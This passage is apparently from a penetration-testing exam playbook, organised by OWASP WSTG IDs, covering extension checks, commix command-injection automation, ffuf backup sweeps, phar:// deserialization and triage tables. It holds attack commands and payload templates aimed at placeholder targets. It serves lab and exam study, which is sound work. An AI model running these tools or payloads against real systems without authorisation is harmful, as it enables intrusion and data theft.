#### <span style="background:#b7e4c7;color:#000">&nbsp;Confirm which extensions execute&nbsp;</span> · `WSTG-CONF-03`

```text
Request the uploaded/known script extension directly and compare: rendered/executed output vs. downloaded/plain-text response.
```

> **Read:** A rendered/executed response means that extension runs server-side; a downloaded/plain-text response means it does not — this fact feeds directly into block E's filter-bypass choice.

| Save to file | Next |
|:---:|---|
| `[x]` | Fact recorded → reuse it in block E. |

**If it fails →** cheatsheet: *Backup and unreferenced file wordlist*.

***

## I. Automation handoff

#### <span style="background:#b7e4c7;color:#000">&nbsp;commix on a confirmed command injection&nbsp;</span> · `WSTG-INPV-12` · `ASYNC`

Run the moment block F confirms a candidate — this replaces the rest of the manual extraction work.

```bash
commix --url="<SCHEME>://<VHOST>/<URL>?<PARAM>=1" --batch
commix -r <REQ_FILE> -p "<PARAM>" --batch
```

> **Read:** commix confirms the same injection a handful of manual requests would prove, and automates encoding variants and blind extraction in one run.
> **Watch:** `-p <PARAM>` pins commix to the field already confirmed — without it, commix retests every field in the saved request, which is slower and noisier. Run one instance at a time.

| Save to file | Next |
|:---:|---|
| `[x]` | Confirmed → read the exact value the scenario asked for. Copy the terminal transcript to the host PC before any reset. |

#### <span style="background:#fff9b0;color:#000">&nbsp;ffuf for backup/extension/directory sweeps&nbsp;</span> · `WSTG-CONF-04` · `ASYNC`

*When:* block H's manual checks did not find the leftover file and the question implies one exists.

```bash
ffuf -u "<SCHEME>://<VHOST>/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,301,302,403 -recursion
```

> **Read:** Reuse Phase 1's calibration discipline — a baseline "not found" response — so hits are not false positives from a soft-404.
> **Watch:** Never more than two fuzzers (ffuf, commix) running at once, same discipline as every other phase.

| Save to file | Next |
|:---:|---|
| `[x]` | A hit found → read it directly, or feed it back into block B/D if it is a readable file outside the web root. |

**If it fails →** cheatsheet: *ffuf and commix flag reference*.

***

## J. File permissions and conditional checks

#### <span style="background:#fff9b0;color:#000">&nbsp;File permission as a consequence, not an entry point&nbsp;</span> · `WSTG-CONF-09`

*When:* a file or directory is already reachable (via block B, D, E or H).

```text
Check: does the directory list its contents? Is the upload folder writable from outside the app? Is a backup readable without authentication?
```

> **Read:** This confirms impact once access already exists — it is not a standalone technique to sweep for independently.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → note as part of the existing finding's impact. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Insecure deserialization&nbsp;</span> · no dedicated WSTG ID in this phase · low priority

*When:* a PHP `phar://` wrapper is reachable, or a serialized blob (`O:8:"stdClass"`, Java's `rO0AB...`) is visible somewhere in the application — never a default sweep.

```text
<PARAM>=phar://<UPLOADED_ARCHIVE>/internal_file.php
```

> **Read:** `phar://` deserialization can trigger a vulnerable `__wakeup`/`__destruct` method if the application has one — treat this strictly as a conditional check, same as NoSQL in Phase 3.

| Save to file | Next |
|:---:|---|
| `[ ]` | Symptom confirmed → investigate further. No symptom → skip, do not test speculatively. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Subdomain takeover — out of scope here&nbsp;</span> · `WSTG-CONF-11`

*When:* a question clearly asks about a dangling DNS record or an abandoned cloud resource. Some vault indexes map this ID to this folder, but it belongs to Phase 1's vhost/DNS discovery — use that phase's block F instead of reinventing it here.

| Save to file | Next |
|:---:|---|
| `[ ]` | Redirect to Phase 1 block F. |

***

## K. Close out

#### <span style="background:#b7e4c7;color:#000">&nbsp;Completeness pass&nbsp;</span> · `MANUAL`

One pass per target, not one per finding.

- Every file/path parameter, upload form and XML-consuming endpoint from the Phase 1 inventory got its matching detection block (B, E, F or G).
- Each confirmed candidate has: an OS/backend fingerprint where relevant, and the technique that produced the value the question asked for.
- Backup/extension enumeration (block H) ran at least once per target, not just on the entry point that already confirmed.
- Every commix/ffuf run used one instance at a time, scoped to a confirmed candidate.
- Each answer is submitted, and saved request files, shells and tool transcripts are copied to the host PC, because a Kali reset erases `recon/`.

***

## Question → where to look

| The question mentions | Run | WSTG |
|---|---|---|
| A download/include/template parameter | Detect traversal (B), fingerprint (C) | ATHZ-01 |
| "Read a file" / "what's in this config" | Traversal (B) or `php://filter` (D) | ATHZ-01 |
| "Get a shell" / "execute code" | LFI escalation (D), upload (E), or command injection (F) | ATHZ-01 / BUSL-08-09 / INPV-12 |
| An upload form is in scope | Upload (E) | BUSL-08, BUSL-09 |
| A ping/diagnostic/conversion feature | Command injection (F) | INPV-12 |
| Application-level `eval`/deserialize sink | Code injection (F's extra) or deserialization (J) | INPV-11 |
| An XML/SOAP/SVG/office-document endpoint | XXE (G) | INPV-07 |
| "What's an exposed backup/config/leftover file?" | Backup & extension fuzzing (H) | CONF-03, CONF-04 |
| "Is this file/directory world-readable/writable?" | File permission check (J) | CONF-09 |
| Dangling DNS / abandoned subdomain | Phase 1 block F, not this phase | CONF-11 |

***

## Discovery → next step

| What you found | Do next |
|---|---|
| A traversal payload renders a real file | Fingerprint OS/backend (C), escalate (D) |
| `php://filter` returns base64 source | Decode it; look for credentials or further sinks before escalating to execution |
| A legitimate upload is reachable but static | Confirm which extensions execute (H), then bypass the weakest layer (E) |
| A separator changes output or timing | Confirm blind with timing if needed, then commix (I) |
| An XML entity value reflects or errors name a file | Read directly (G), or pivot to SSRF if the question wants internal access |
| Nothing reflects from a raw XML payload | Try XInclude or the blind/OOB DTD variant, confirming listener reachability first |
| A backup/leftover file is found | Read it directly, or feed it through traversal if outside the web root |
| commix/ffuf finds nothing | Re-confirm the manual probe first; a tool miss does not disprove manual evidence |
| A `phar://` wrapper or serialized blob appears | Treat as a conditional deserialization check (J), not a default sweep |
| The question is really about a subdomain/DNS record | Phase 1 block F, not this phase |

***

## Troubleshooting

| What happens | What to do |
|---|---|
| Nothing changes for any traversal depth or encoding | Try the other OS's separator once, then this parameter is genuinely not it — move on |
| Traversal renders but every escalation fails | Re-check the backend is actually PHP, the log/session path for this distro, and `allow_url_include`; a failed wrapper does not disprove LFI |
| Upload stores the file but it never executes | Confirm which extensions actually run (block H) before assuming the filter is unbeatable; try `.htaccess` or a directory-escaping filename |
| A command separator causes no visible change | Confirm with a timing payload before assuming no injection; check the separator matches the fingerprinted OS/shell |
| An XML payload reflects nothing at all | Try XInclude, a forced parser error, or the blind/OOB DTD variant; confirm the listener is actually reachable |
| Every request returns an identical generic error page | A WAF or a generic error handler — Phase 1 block M, then Phase 8 encoding tricks |
| commix/ffuf finds nothing or the VM lags | Re-confirm the manual probe first; check one instance is running, not two heavy tools at once |
| A value from OOB exfiltration never arrives | Confirm the listener is on the same reachable subnet, not assuming public internet access — Kali has none on exam day |
| Kali resets | Restore saved requests, shells and notes from the host PC; refresh session tokens before retrying |

***
